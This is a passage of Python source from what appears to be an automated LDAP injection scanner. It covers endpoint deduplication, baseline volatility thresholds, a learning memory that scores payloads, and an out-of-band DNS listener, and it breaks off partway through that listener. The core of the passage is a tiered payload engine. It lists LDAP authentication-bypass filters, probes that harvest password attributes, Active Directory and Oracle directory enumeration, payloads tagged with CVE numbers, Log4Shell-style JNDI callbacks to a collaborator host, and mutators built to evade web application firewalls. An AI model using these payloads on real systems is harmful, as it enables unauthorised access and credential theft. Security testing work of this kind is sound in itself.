    def normalize(eps: List[Endpoint]) -> List[Endpoint]:
        seen: Dict[str, Endpoint] = {}
        for ep in eps:
            p  = urlparse(ep.url)
            ct = "json" if ep.use_json else "form"
            k  = (f"{ep.method.upper()}:"
                  f"{p.netloc.lower()}"
                  f"{(p.path.rstrip('/') or '/').lower()}"
                  f":{ct}:{ep.auth_state.value}")
            if k in seen:
                ex = seen[k]
                ex.params    = list(dict.fromkeys(
                    ex.params + ep.params))[:12]
                ex.ldap_prob = max(ex.ldap_prob, ep.ldap_prob)
                ex.is_auth_ep= ex.is_auth_ep or ep.is_auth_ep
            else:
                seen[k] = ep
        return list(seen.values())

    @staticmethod
    def clone_for_auth(eps: List[Endpoint]) -> List[Endpoint]:
        """
        Clone each endpoint into unauth + auth variants.
        Auth variants only added when client has auth session available.
        """
        cloned: List[Endpoint] = []
        for ep in eps:
            # Unauth variant always added
            ep.auth_state = AuthState.UNAUTH
            cloned.append(ep)
            # Auth variant
            import copy
            auth_ep           = copy.deepcopy(ep)
            auth_ep.auth_state = AuthState.AUTH
            cloned.append(auth_ep)
        return cloned
# ═══════════════════════════════════════════════════════════════════════════════
# §13  PHASE 2 — DUAL-STATE BASELINE COLLECTION
# ═══════════════════════════════════════════════════════════════════════════════

class VolatilityClassifier:
    """
    Classifies baseline response stability from sample variance.
    Drives all diff thresholds throughout the detection pipeline.
    """

    @staticmethod
    def classify(len_samples: List[int]) -> VolatilityClass:
        """Categorize endpoint volatility based on length variance (v3.0)."""
        if len(len_samples) < 2:
            return VolatilityClass.STATIC
        
        # IQR-based outlier removal before computing variance
        s = sorted(len_samples)
        q1, q3 = s[len(s)//4], s[3*len(s)//4]
        iqr = q3 - q1
        clean = [x for x in s if (q1 - 1.5*iqr) <= x <= (q3 + 1.5*iqr)] or s
        
        mean = sum(clean) / len(clean)
        if mean < 1:
            return VolatilityClass.STATIC
            
        std = statistics.stdev(clean) if len(clean) > 1 else 0
        cv  = std / max(mean, 1)
        
        if cv < 0.05:  return VolatilityClass.STATIC
        if cv < 0.25:  return VolatilityClass.UNSTABLE
        return VolatilityClass.HIGHLY_DYNAMIC

    @staticmethod
    def calibrate_thresholds(
        vol: VolatilityClass
    ) -> Tuple[float, float]:
        """
        Returns (diff_threshold, bool_threshold) calibrated to volatility (v3.0).
        diff_threshold: minimum sim_delta to count as structural change.
        bool_threshold: minimum TRUE/FALSE delta for boolean oracle.
        """
        if vol == VolatilityClass.STATIC:
            return 0.08, 0.10      # was 0.05, 0.08
        elif vol == VolatilityClass.UNSTABLE:
            return 0.12, 0.18      # was 0.10, 0.15
        else:
            return 0.30, 0.38      # was 0.25, 0.30


# [removed 189 lines -- class BaselineCollector superseded by core/baseline.py]

# ═══════════════════════════════════════════════════════════════════════════════
# §14  PAYLOAD ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

class PayloadEngine:
    """
    Tier-structured LDAP injection payload generator.

    Tier 0 — 3 probes  — always run, free from injection budget
    Tier 1 — 8 payloads — runs when Tier 0 signals
    Tier 2 — 6 payloads — boolean oracle confirmation
    Tier 3 — dynamic   — WAF bypass variants from successful T1 payload
    Tier 4 — 3 payloads — OOB (collab host required)

    CVEPayloadBank trimmed to 15 payloads where the vulnerability
    pattern is detectable from HTTP responses.
    """

    @dataclass
    class Mutator:
        """
        Helper for obfuscating and mutating LDAP payloads.
        Useful for bypassing WAFs and filters.
        """
        @staticmethod
        def url_encode(text: str) -> str:
            return quote(text)

        @staticmethod
        def double_url_encode(text: str) -> str:
            return quote(quote(text))

        @staticmethod
        def hex_encode(text: str) -> str:
            return "".join(f"\\{ord(c):02x}" for c in text)

        @staticmethod
        def hex_upper_encode(text: str) -> str:
            """Bypass some filters requiring uppercase hex (v3.0)."""
            return "".join(f"\\{ord(c):02X}" for c in text)

        @staticmethod
        def null_middle_encode(text: str) -> str:
            """Insert null byte in middle of string (v3.0)."""
            if not text: return text
            mid = len(text) // 2
            return text[:mid] + "\x00" + text[mid:]

        @staticmethod
        def html_entity_encode(text: str) -> str:
            """Bypass some web-level filters that decode HTML entities (v3.0)."""
            return "".join(f"&#{ord(c)};" for c in text)

        @staticmethod
        def char_encode(text: str) -> str:
            # Replace structural chars with hex equivalents
            rep = {
                "*": "\\2a", "(": "\\28", ")": "\\29",
                "&": "\\26", "|": "\\7c", "=": "\\3d",
                "\\": "\\5c", "\x00": "\\00", "/": "\\2f",
                ":": "\\3a", " ": "\\20",
            }
            return "".join(rep.get(c, c) for c in text)

        @staticmethod
        def case_mutate(text: str) -> str:
            # Modifies case of word-like segments (common in LDAP attributes)
            def repl(m):
                s = m.group(0)
                if random.random() > 0.5:
                    return s.upper()
                return s.lower()
            return re.sub(r'[a-zA-Z]{3,}', repl, text)

        @staticmethod
        def null_truncate(text: str) -> str:
            return text + "\x00"

        @staticmethod
        def null_byte_encode(text: str) -> str:
            return text + "%00"

        @staticmethod
        def double_url_structural(text: str) -> str:
            """Double encode only structural LDAP characters (v3.0)."""
            rep = {"*": "%252a", "(": "%2528", ")": "%2529", "&": "%2526", "|": "%257c", "=": "%253d"}
            return "".join(rep.get(c, c) for c in text)

        @staticmethod
        def unicode_fullwidth(text: str) -> str:
            """Bypass some filters by using fullwidth Unicode (v3.0)."""
            return "".join(chr(ord(c) + 0xFEE0) if 0x21 <= ord(c) <= 0x7E else c for c in text)

    P = Payload  # alias

    # ── Tier 0: Always-run qualifying probes ─────────────────────────────────

    TIER0_PROBES = [
        Payload("*",            "T0: wildcard probe",
                "wildcard",     PayloadTier.TIER0_PROBE,  10),
        Payload(")",            "T0: paren syntax probe",
                "syntax",       PayloadTier.TIER0_PROBE,  9),
        Payload(")(uid=*)(x=",  "T0: structural inject probe",
                "structural",   PayloadTier.TIER0_PROBE,  8),
    ]

    # ── Tier 1: Core high-signal payloads ────────────────────────────────────

    TIER1_CORE = [
        Payload("*)(uid=*))",             "T1: uid auth bypass",
                "auth_bypass",  PayloadTier.TIER1_CORE,   10, "any"),
        Payload("*(|(objectClass=*))",    "T1: always-true objectClass",
                "bool_true",    PayloadTier.TIER1_CORE,   10, "any"),
        Payload("admin)(|(a=b))",         "T1: admin always-true OR",
                "auth_bypass",  PayloadTier.TIER1_CORE,   9,  "login"),
        Payload("*)(|(uid=*)(cn=*))",     "T1: OR chain bypass",
                "or_chain",     PayloadTier.TIER1_CORE,   9,  "any"),
        Payload(")(uid=*))(|(uid=",       "T1: double inject probe",
                "structural",   PayloadTier.TIER1_CORE,   8,  "any"),
        Payload("admin\x00",              "T1: null byte truncation",
                "null_byte",    PayloadTier.TIER1_CORE,   8,  "any"),
        Payload("%2a%29%28uid%3d%2a%29%29","T1: URL-enc bypass",
                "url_encoded",  PayloadTier.TIER1_CORE,   7,  "any",
                encoded_already=True),
        Payload("*)(|(sAMAccountName=*))", "T1: AD sAM bypass",
                "ad_bypass",    PayloadTier.TIER1_CORE,   9,
                "any", "ad"),
        # New: Attribute Injection (CNES-style)
        Payload("mail=*)(mail=*",          "T1: attribute injection",
                "attr_inject",  PayloadTier.TIER1_CORE,   8,  "any"),
        # New: DN Injection
        Payload("cn=admin,dc=*",          "T1: DN injection",
                "dn_inject",    PayloadTier.TIER1_CORE,   8,  "any"),
        # Wave 3: AD OID Payload Expansion (§11.1)
        Payload("admin)(sAMAccountName:1.2.840.113556.1.4.803:=512)", 
                "T1-AD: OID Bitwise AND (v3.0)",
                "ad_bypass",    PayloadTier.TIER1_CORE,   9,  "any", "ad"),
        Payload("admin)(givenName:1.2.840.113556.1.4.1941:=admin)",
                "T1-AD: OID Rule-In-Chain (v3.0)",
                "ad_bypass",    PayloadTier.TIER1_CORE,   9,  "any", "ad"),
        Payload("admin)(userAccountControl:1.2.840.113556.1.4.803:=2)",
                "T1-AD: OID UAC Disabled (v3.0)",
                "ad_bypass",    PayloadTier.TIER1_CORE,   8,  "any", "ad"),
        # Wave 3: Sensitive Attribute Harvesting (§11.2)
        Payload("*)(|(userPassword=*)(unicodePwd=*)(shadowPassword=*)(shadowLastChange=*))",
                "T1: Attr Enum (Auth/Audit) (v3.0)",
                "attr_harvest", PayloadTier.TIER1_CORE,   9,  "any"),
        Payload("*)(|(unixHomeDirectory=*)(homeDirectory=*)(scriptPath=*))",
                "T1: Attr Enum (System) (v3.0)",
                "attr_harvest", PayloadTier.TIER1_CORE,   9,  "any"),
        Payload("*)(|(description=*)(info=*)(comment=*)(notes=*))",
                "T1: Attr Enum (Leaked Info) (v3.0)",
                "attr_harvest", PayloadTier.TIER1_CORE,   7,  "any"),
        # Wave 3: Oracle Directory Server (ODS) specific (§11.3) (Fix 9)
        Payload("*(|(orclguid=*))",        "T1-ODS: orclguid probe",
                "ods_enum",     PayloadTier.TIER1_CORE,   8,  "any"),
        Payload("*(|(orclNetDescString=*))", "T1-ODS: NetDesc probe",
                "ods_enum",     PayloadTier.TIER1_CORE,   8,  "any"),
    ]

    # ── Tier 1 server-specific additions ─────────────────────────────────────

    TIER1_AD = [
        Payload("*(|(sAMAccountName=Administrator))",
                "T1-AD: admin sAM probe",
                "ad_enum",      PayloadTier.TIER1_CORE,   8,
                "any", "ad"),
        Payload("*(|(userPrincipalName=*))",
                "T1-AD: UPN wildcard",
                "ad_bypass",    PayloadTier.TIER1_CORE,   8,
                "any", "ad"),
    ]

    TIER1_OPENLDAP = [
        Payload("*(|(uid=*))",            "T1-OL: uid wildcard",
                "ol_bypass",    PayloadTier.TIER1_CORE,   9,
                "any", "openldap"),
        Payload("*(|(uidNumber=0))",      "T1-OL: root uid",
                "ol_enum",      PayloadTier.TIER1_CORE,   8,
                "any", "openldap"),
    ]

    # ── Framework-specific Tier 1 ─────────────────────────────────────────────

    TIER1_SPRING = [
        Payload("*)(|(cn=*)(uid=*))",     "T1-Spring: template bypass",
                "spring_ldap",  PayloadTier.TIER1_CORE,   9,
                "login"),
        Payload("admin)(|(cn=Admin*)(",   "T1-Spring: Security bypass",
                "spring_ldap",  PayloadTier.TIER1_CORE,   9,
                "login"),
    ]

    TIER1_SHIRO = [
        Payload("*)(uid=*)(",             "T1-Shiro: realm bypass",
                "shiro_ldap",   PayloadTier.TIER1_CORE,   10,
                "login"),
    ]

    TIER1_ASPNET = [
        Payload("admin)(&(objectClass=*))", "T1-ADSI: AND short-circuit",
                "adsi_bypass",  PayloadTier.TIER1_CORE,   9,
                "login"),
    ]

    # ── Tier 2: Boolean oracle confirmation ───────────────────────────────────

    TIER2_BOOLEAN = [
        Payload("*(|(uid=a*))",           "T2: TRUE uid prefix-a",
                "bool_true",    PayloadTier.TIER2_BOOLEAN, 8),
        Payload("*(|(uid=ZZZQQQXXX99z*))", "T2: FALSE uid impossible",
                "bool_false",   PayloadTier.TIER2_BOOLEAN, 8),
        Payload("*(|(objectClass=person))","T2: TRUE objectClass person",
                "bool_true",    PayloadTier.TIER2_BOOLEAN, 7),
        Payload("*(|(objectClass=ZZZZFAKE))","T2: FALSE objectClass fake",
                "bool_false",   PayloadTier.TIER2_BOOLEAN, 7),
        Payload("*(!(uid=ZZZQQQXXX99z))", "T2: NOT-false = always-true",
                "bool_true",    PayloadTier.TIER2_BOOLEAN, 7),
        Payload("*(|(uid=admin))",        "T2: uid=admin existence check",
                "bool_enum",    PayloadTier.TIER2_BOOLEAN, 6),
    ]

    # ── CVE Payload Bank (trimmed — HTTP-detectable only) ────────────────────

    CVE_PAYLOADS = [
        # Shiro CVE-2016-4437
        Payload("*)(uid=*)(",
                "CVE-2016-4437: Shiro realm",
                "cve_shiro",    PayloadTier.TIER1_CORE,   10, "login"),
        # Spring CVE-2019-3778
        Payload("*)(|(sAMAccountName=*))",
                "CVE-2019-3778: Spring LDAP",
                "cve_spring",   PayloadTier.TIER1_CORE,   10, "login"),
        # OpenLDAP null byte CVE-2009-1184
        Payload("admin\x00",
                "CVE-2009-1184: null-byte trunc",
                "cve_null",     PayloadTier.TIER1_CORE,   9, "any"),
        # ldap3 empty bind CVE-2021-33880
        Payload("",
                "CVE-2021-33880: ldap3 empty bind",
                "cve_ldap3",    PayloadTier.TIER1_CORE,   10, "login"),
        Payload(" ",
                "CVE-2021-33880: ldap3 space bind",
                "cve_ldap3",    PayloadTier.TIER1_CORE,   9,  "login"),
        # JNDI LDAP CVE-2021-44228 (Log4Shell surface)
        Payload("${jndi:ldap://oob.placeholder/a}",
                "CVE-2021-44228: Log4Shell JNDI",
                "cve_log4shell",PayloadTier.TIER4_OOB,    8,  "any"),
        # NSS CVE-2008-5500
        Payload("*)(|(uid=*)(",
                "CVE-2008-5500: NSS LDAP bypass",
                "cve_nss",      PayloadTier.TIER1_CORE,   9,  "any"),
        # AD noPac CVE-2021-42287
        Payload("*(|(sAMAccountName=DC$*))",
                "CVE-2021-42287: noPac probe",
                "cve_nopac",    PayloadTier.TIER1_CORE,   8,
                "any", "ad"),
        # JNDI JBoss CVE-2010-3700
        Payload(")(|(objectClass=*)(\x00",
                "CVE-2010-3700: JNDI inject",
                "cve_jboss",    PayloadTier.TIER1_CORE,   8,  "any"),
        # ManageEngine CVE-2022-47966
        Payload("*)(|(uid=*)(cn=*)(mail=*))",
                "CVE-2022-47966: ManageEngine OR",
                "cve_manage",   PayloadTier.TIER1_CORE,   8,  "any"),
        # VMware CVE-2021-22057
        Payload("admin)(|(objectClass=*)(",
                "CVE-2021-22057: VMware Workspace",
                "cve_vmware",   PayloadTier.TIER1_CORE,   8,  "login"),
        # Cisco ISE CVE-2022-20822
        Payload("*(|(uid=admin)(uid=administrator))",
                "CVE-2022-20822: Cisco ISE",
                "cve_cisco",    PayloadTier.TIER1_CORE,   8,  "any"),
        # Openfire CVE-2023-32315
        Payload(")(|(cn=admin)(",
                "CVE-2023-32315: Openfire bypass",
                "cve_openfire", PayloadTier.TIER1_CORE,   9,  "login"),
        # Citrix CVE-2023-3519
        Payload("*)(|(sAMAccountName=*)(uid=*))",
                "CVE-2023-3519: Citrix ADC",
                "cve_citrix",   PayloadTier.TIER1_CORE,   8,  "any"),
        # Confluence CVE-2022-26134 variant
        Payload("*)(|(cn=confluence*)(uid=*)",
                "CVE-2022-26134: Confluence LDAP",
                "cve_confluence",PayloadTier.TIER1_CORE,  7,  "any"),
    ]

    @classmethod
    def build_tier5_mutated(cls, base_payloads: List[Payload]) -> List[Payload]:
        """
        Takes successful or high-conf payloads and generates mutated variants.
        """
        mutated: List[Payload] = []
        for p in base_payloads:
            # Skip Tier 0 probes or structural probes for mutation if needed, 
            # but usually we want to mutate everything that might work.
            
            # 1. Hex encoding
            mutated.append(cls.P(
                cls.Mutator.hex_encode(p.raw),
                f"T5: hex-encoded {p.desc}",
                f"{p.technique}_hex", PayloadTier.TIER5_MUTATION, p.priority - 1
            ))
            # 2. Char encoding (structural only)
            mutated.append(cls.P(
                cls.Mutator.char_encode(p.raw),
                f"T5: char-encoded {p.desc}",
                f"{p.technique}_enc", PayloadTier.TIER5_MUTATION, p.priority - 1
            ))
            # 3. Double URL encoding
            if not p.encoded_already:
                mutated.append(cls.P(
                    cls.Mutator.double_url_encode(p.raw),
                    f"T5: dbl-url-encoded {p.desc}",
                    f"{p.technique}_denc", PayloadTier.TIER5_MUTATION, p.priority - 2
                ))
            # 4. Null byte truncation (if not already present)
            if "\x00" not in p.raw:
                mutated.append(cls.P(
                    cls.Mutator.null_truncate(p.raw),
                    f"T5: null-truncated {p.desc}",
                    f"{p.technique}_null", PayloadTier.TIER5_MUTATION, p.priority - 1
                ))
            # 5. Case mutation
            mut_case = cls.Mutator.case_mutate(p.raw)
            if mut_case != p.raw:
                mutated.append(cls.P(
                    mut_case,
                    f"T5: case-mutated {p.desc}",
                    f"{p.technique}_case", PayloadTier.TIER5_MUTATION, p.priority - 2
                ))
            # 6. HTML entity encoding
            mutated.append(cls.P(
                cls.Mutator.html_entity_encode(p.raw),
                f"T5: html-ent {p.desc}",
                f"{p.technique}_hent", PayloadTier.TIER5_MUTATION, p.priority - 2
            ))
            # 7. Null-byte middle insertion
            if len(p.raw) > 2 and "\x00" not in p.raw:
                mutated.append(cls.P(
                    cls.Mutator.null_middle_encode(p.raw),
                    f"T5: null-mid {p.desc}",
                    f"{p.technique}_nmid", PayloadTier.TIER5_MUTATION, p.priority - 2
                ))
            # 8. Unicode Fullwidth (v3.0)
            mutated.append(cls.P(
                cls.Mutator.unicode_fullwidth(p.raw),
                f"T5: unicode-fw {p.desc}",
                f"{p.technique}_ufw", PayloadTier.TIER5_MUTATION, p.priority - 2
            ))
            # 9. Double URL Structural (v3.0)
            mutated.append(cls.P(
                cls.Mutator.double_url_structural(p.raw),
                f"T5: dbl-url-struct {p.desc}",
                f"{p.technique}_dstruct", PayloadTier.TIER5_MUTATION, p.priority - 2
            ))
        return mutated

    @classmethod
    def build_dn_injection(cls, domain: str) -> List[Payload]:
        """Wave 3: Dynamic DN injection factory based on target domain apex (§12)."""
        dc_str = domain_to_dc(domain) # e.g., dc=example,dc=com
        
        payloads = [
            Payload(f"*,{dc_str}", "T1: Apex Wildcard DN", "dn_inject", PayloadTier.TIER1_CORE, 6),
            # AD UPN Format
            Payload(f"Administrator@{domain}", "T1-AD: UPN DN", "dn_inject", PayloadTier.TIER1_CORE, 8, "login", "ad"),
            # NTLM Format
            Payload(f"{domain.split('.')[0]}\\Administrator", "T1-AD: NTLM DN", "dn_inject", PayloadTier.TIER1_CORE, 8, "login", "ad"),
        ]
        
        # Build common OU paths
        for ou in ["Users", "Admins", "Accounts", "Corporate"]:
            payloads.append(Payload(
                f"cn=admin,ou={ou},{dc_str}", 
                f"T1: Full path DN ({ou})", 
                "dn_inject", PayloadTier.TIER1_CORE, 7
            ))
            
        return payloads

    # ── WAF Bypass Encoding Functions ────────────────────────────────────────

    _ENCODINGS = [
        ("url",        lambda s: quote(s, safe="")),
        ("double_url", lambda s: quote(quote(s, safe=""), safe="")),
        ("hex",        lambda s: "".join(f"\\{ord(c):02x}" for c in s)),
        ("unicode_fw", lambda s: "".join(
            chr(ord(c) + 0xFEE0) if 0x21 <= ord(c) <= 0x7E else c
            for c in s)),
        ("tab_space",  lambda s: re.sub(
            r"([a-zA-Z]+)(=)", r"\1\t=", s, count=1)),
    ]

    @classmethod
    def _payload_ok(cls, raw: str,
                    survived: Set[str]) -> bool:
        """Check if payload's special chars survived WAF."""
        specials = {c for c in raw if c in LDAP_METACHAR_SET}
        return specials.issubset(survived) if specials else True

    @classmethod
    def build_tier0(cls) -> List[Payload]:
        """Tier 0 probes — always run, 3 payloads."""
        return list(cls.TIER0_PROBES)

    @classmethod
    def build_tier1(cls,
                    server_type: str = "generic",
                    framework: str   = "generic",
                    context: str     = "any",
                    survived: Optional[Set[str]] = None,
                    failed: Optional[Set[str]]   = None,
                    include_cve: bool = True,
                    limit: int = 8
                    ) -> List[Payload]:
        """
        Build Tier 1 payload list.
        Filtered by server type, framework, context, WAF survival.
        """
        survived = survived or set(LDAP_METACHAR_SET)
        failed   = failed   or set()

        payloads: List[Payload] = []

        # Base Tier 1
        payloads.extend(cls.TIER1_CORE)

        # Server-specific additions
        if server_type in ("ad", "activedirectory"):
            payloads.extend(cls.TIER1_AD)
        elif server_type in ("openldap", "389ds"):
            payloads.extend(cls.TIER1_OPENLDAP)

        # Framework-specific additions
        if framework == "spring":
            payloads.extend(cls.TIER1_SPRING)
        elif framework == "shiro":
            payloads.extend(cls.TIER1_SHIRO)
        elif framework == "aspnet":
            payloads.extend(cls.TIER1_ASPNET)

        # CVE bank
        if include_cve:
            cve_payloads = [
                p for p in cls.CVE_PAYLOADS
                if p.tier == PayloadTier.TIER1_CORE
            ]
            payloads.extend(cve_payloads)

        # Filter by context
        payloads = [
            p for p in payloads
            if p.context in ("any", context)
        ]

        # Filter by server
        payloads = [
            p for p in payloads
            if p.server in ("any", server_type, "generic")
        ]

        # Filter by WAF survival
        payloads = [
            p for p in payloads
            if cls._payload_ok(p.raw, survived)
        ]

        # Remove known failures
        payloads = [p for p in payloads
                    if p.raw not in failed]

        # Deduplicate
        seen: Set[str] = set()
        unique: List[Payload] = []
        for p in payloads:
            if p.raw not in seen:
                seen.add(p.raw)
                unique.append(p)

        # Sort by priority
        unique.sort(key=lambda p: -p.priority)
        return unique[:8]  # Hard cap at 8 for Tier 1

    @classmethod
    def build_tier2(cls,
                    context: str = "any",
                    survived: Optional[Set[str]] = None
                    ) -> List[Payload]:
        """Tier 2 boolean oracle payloads."""
        survived = survived or set(LDAP_METACHAR_SET)
        return [
            p for p in cls.TIER2_BOOLEAN
            if cls._payload_ok(p.raw, survived)
        ]

    @classmethod
    def build_tier3_waf(cls,
                         trigger_payload: Payload,
                         survived: Set[str]
                         ) -> List[Payload]:
        """
        Generate WAF bypass variants from the payload that triggered a signal.
        Only called when WAF is detected and signal needs confirmation.
        Max 4 variants.
        """
        raw      = trigger_payload.raw
        variants: List[Payload] = []
        for enc_name, enc_fn in cls._ENCODINGS:
            try:
                encoded  = enc_fn(raw)
                specials = {
                    c for c in encoded
                    if c in LDAP_METACHAR_SET
                }
                if specials.issubset(survived) and encoded != raw:
                    variants.append(Payload(
                        raw=encoded,
                        desc=f"T3-WAF [{enc_name}]: "
                             f"{trigger_payload.desc}",
                        technique=f"waf_{enc_name}",
                        tier=PayloadTier.TIER3_WAF,
                        priority=trigger_payload.priority - 1,
                    ))
            except Exception:
                pass
        return variants[:4]

    @classmethod
    def build_tier4_oob(cls,
                         collab_host: str,
                         scan_id: str) -> List[Payload]:
        """OOB payloads — only when collab host configured."""
        if not collab_host:
            return []
        host = collab_host.strip().rstrip("/")
        uid  = scan_id[:8]
        raw_list = [
            (f")(|(objectClass=ldap://{host}/{uid}))",
             "T4-OOB: filter-embedded referral"),
            (f"${{jndi:ldap://{host}/{uid}}}",
             "T4-OOB: JNDI LDAP (Java backends)"),
            (f"*)(|(ref=ldap://{host}/))",
             "T4-OOB: ref attribute referral"),
        ]
        return [
            Payload(raw=r, desc=d,
                    technique="oob_referral",
                    tier=PayloadTier.TIER4_OOB,
                    priority=9)
            for r, d in raw_list
        ]

    @classmethod
    def build_tier6_second_order(cls, uid: str) -> List[Payload]:
        """Probes for second-order reflections."""
        marker = f"HELLHOUND_{uid}"
        return [
            Payload(marker, "T6: second-order reflection marker",
                    "second_order", PayloadTier.TIER6_SECOND_ORDER, 10),
            Payload(f"{marker}*)(uid=*", "T6: second-order break-out probe",
                    "second_order", PayloadTier.TIER6_SECOND_ORDER, 9),
        ]


# ── Learning Memory ───────────────────────────────────────────────────────────

class LearningMemory:
    """
    Per-scan EMA-scored payload performance tracking.
    Feeds payload ordering for later endpoints in the scan queue.
    Wave 4: Path-scoped EMA ensures high-performance payloads in one path 
    don't skew the budget in unrelated paths (§7.3).
    """

    _DECAY = 0.85

    def __init__(self):
        # keyed by path prefix (scope)
        self._ema:      Dict[str, Dict[str, float]] = { "global": {} }
        self._failed:   Dict[str, Set[str]]         = { "global": set() }
        self._success:  Dict[str, Set[str]]         = { "global": set() }
        self._attempts: Dict[str, Dict[str, int]]   = { "global": {} }
        self._lock      = threading.Lock()

    def _get_scope(self, url: str) -> str:
        """Wave 4: Determine path scope from URL (§7.3)."""
        p = urlparse(url).path.rstrip('/')
        if not p: return "/"
        # Group by first two path segments for meaningful scoping
        segs = p.split('/')[:3]
        return "/".join(segs)

    def mark_success(self, url: str, raw: str) -> None:
        scope = self._get_scope(url)
        with self._lock:
            for s in [scope, "global"]:
                self._success.setdefault(s, set()).add(raw)
                ema_map = self._ema.setdefault(s, {})
                attempts = self._attempts.setdefault(s, {})
                prev = ema_map.get(raw, 0.5)
                ema_map[raw] = self._DECAY * prev + (1 - self._DECAY)
                attempts[raw] = attempts.get(raw, 0) + 1

    def mark_failure(self, url: str, raw: str) -> None:
        scope = self._get_scope(url)
        with self._lock:
            for s in [scope, "global"]:
                ema_map = self._ema.setdefault(s, {})
                attempts = self._attempts.setdefault(s, {})
                prev = ema_map.get(raw, 0.5)
                ema_map[raw] = self._DECAY * prev
                attempts[raw] = attempts.get(raw, 0) + 1

    def mark_blocked(self, raw: str) -> None:
        """WAF blocks remain global for safety."""
        with self._lock:
            self._failed["global"].add(raw)

    def should_skip(self, raw: str) -> bool:
        with self._lock:
            return raw in self._failed["global"]

    def ema_score(self, url: str, raw: str) -> float:
        scope = self._get_scope(url)
        with self._lock:
            # Prefer path-specific score, fall back to global
            if scope in self._ema and raw in self._ema[scope]:
                return self._ema[scope][raw]
            return self._ema["global"].get(raw, 0.5)

    def sort_by_score(self, url: str, payloads: List[Payload]) -> List[Payload]:
        scope = self._get_scope(url)
        with self._lock:
            scores = self._ema.get(scope, self._ema["global"])
        return sorted(
            payloads,
            key=lambda p: (-scores.get(p.raw, self._ema["global"].get(p.raw, 0.5)), -p.priority)
        )

    @property
    def failed_payloads(self) -> Set[str]:
        with self._lock:
            return set(self._failed["global"])

    def stats(self) -> Dict[str, Any]:
        with self._lock:
            top = sorted(
                self._ema["global"].items(),
                key=lambda x: x[1], reverse=True
            )[:5]
            return {
                "tracked_paths": len(self._ema),
                "success_total": len(self._success["global"]),
                "failed_global": len(self._failed["global"]),
                "top_ema":  [(r[:40], f"{s:.2f}")
                             for r, s in top],
            }
# ═══════════════════════════════════════════════════════════════════════════════
# §15  PHASE 5 — DETECTION PIPELINE
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 12 lines -- class DetectionResult superseded by core/detection_pipeline.py Candidate]


# [removed 568 lines -- class DetectionPipeline superseded by core/detection_pipeline.py]

# ═══════════════════════════════════════════════════════════════════════════════
# §16  PHASE 6 — VERIFICATION ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

def binomial_cdf(k: int, n: int, p: float = 0.5) -> float:
    """
    ENHANCEMENT #6: Compute binomial CDF for statistical significance testing.
    Returns P(X <= k) where X ~ Binomial(n, p).
    Used to replace simple 2/3 threshold with proper statistical test.
    """
    from math import comb
    cdf = 0.0
    for i in range(k + 1):
        cdf += comb(n, i) * (p ** i) * ((1 - p) ** (n - i))
    return cdf

def is_statistically_significant(hits: int, trials: int, alpha: float = 0.05, p_null: float = 0.5) -> bool:
    """
    ENHANCEMENT #6: Determine if replay hits are statistically significant.
    H0: P(injection works) = 0.5 (random/baseline behavior)
    H1: P(injection works) > 0.5
    Returns True if p-value < alpha (reject H0, signal is significant).
    """
    # Right-tailed test: p-value = P(X >= observed | H0)
    cdf_value = binomial_cdf(hits - 1, trials, p_null)
    p_value = 1.0 - cdf_value
    return p_value < alpha

# [removed 98 lines -- class AnyOneMethodVerifier superseded by core/fp_filter.py (FalsePositiveFilter layers)]


# [removed 419 lines -- class ThreeStepVerifier superseded by core/fp_filter.py (FalsePositiveFilter layers)]


# [removed 274 lines -- class FalsePositiveFilter superseded by core/fp_filter.py]

# ═══════════════════════════════════════════════════════════════════════════════
# §17  OOB LISTENER — DNS/HTTP callback detection
# ═══════════════════════════════════════════════════════════════════════════════

class OOBListener:
    """
    DNS OOB listener for LDAP referral and JNDI injection detection.
    Uses dnslib when available, falls back to raw UDP socket parsing.
    Sends NXDOMAIN replies to suppress retry storms.
    ENHANCEMENT #4: Per-payload unique OOB subdomains for callback correlation.
    """

    def __init__(self, collab_domain: str, scan_id: str, port: int = 53):
        self._domain   = collab_domain.lower().rstrip(".")
        self._scan_id  = scan_id
        self._port     = port
        self._received: List[Dict[str, str]] = []
        self._lock     = threading.Lock()
        self._running  = False
        self._sock:    Optional[socket.socket] = None
        self._bound_port = 0
        # ENHANCEMENT #4: Payload correlation map: subdomain -> (param_name, endpoint_url)
        self._payload_map: Dict[str, Tuple[str, str]] = {}

    def start(self) -> int:
        """Start listener. Returns bound port (0 if failed)."""
        for try_port in (self._port, 5353, 15353, 25353):
            try:
                self._sock = socket.socket(
                    socket.AF_INET, socket.SOCK_DGRAM)
                self._sock.setsockopt(
                    socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                self._sock.bind(("0.0.0.0", try_port))
                self._sock.settimeout(1.0)
                self._running    = True
                self._bound_port = try_port
                threading.Thread(
                    target=self._serve, daemon=True).start()
                info(f"  OOB listener: UDP port {try_port} "
                     f"({'dnslib' if _DNSLIB_OK else 'raw-UDP'}) "
                     f"domain={self._domain}")
                return try_port
            except OSError:
                continue
        warn("  OOB listener: could not bind — "
             "OOB detection disabled")
        return 0

    def stop(self) -> None:
        self._running = False
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass

    def register_payload(self, param_name: str, endpoint_url: str) -> str:
        """
        ENHANCEMENT #4: Generate unique OOB subdomain for a payload.
        Returns the generated subdomain for use in injection payloads.
        Format: {scan_id[:6]}.{param_hash[:6]}.{collab_domain}
        """
        param_hash = hashlib.md5(param_name.encode()).hexdigest()[:6]
        subdomain = f"{self._scan_id[:6]}.{param_hash}"
        
        with self._lock:
            self._payload_map[subdomain] = (param_name, endpoint_url)
        
        return f"{subdomain}.{self._domain}"

    def get_payload_info(self, subdomain: str) -> Optional[Tuple[str, str]]:
        """ENHANCEMENT #4: Look up originating parameter and endpoint from subdomain."""
        with self._lock:
            return self._payload_map.get(subdomain)

    def _parse_qname_raw(self, data: bytes) -> str:
        """Minimal DNS qname parser (fallback when dnslib absent)."""
        try:
            offset = 12
            labels: List[str] = []
            while offset < len(data):
                ln = data[offset]
                if ln == 0:
                    break
                labels.append(
                    data[offset+1:offset+1+ln].decode(
                        "ascii", errors="replace"))
                offset += 1 + ln
            return ".".join(labels).lower()
        except Exception:
            return ""

    def _handle_dnslib(self, data: bytes,
                        addr: Tuple) -> None:
        """Handle DNS query with dnslib — send NXDOMAIN reply."""
        try:
            request = dnslib.DNSRecord.parse(data)
            qname   = str(request.q.qname).lower().rstrip(".")
            qtype   = str(dnslib.QTYPE.get(
                request.q.qtype, "UNKNOWN"))
            if self._domain in qname:
                # ENHANCEMENT #4: Extract subdomain and correlate to payload
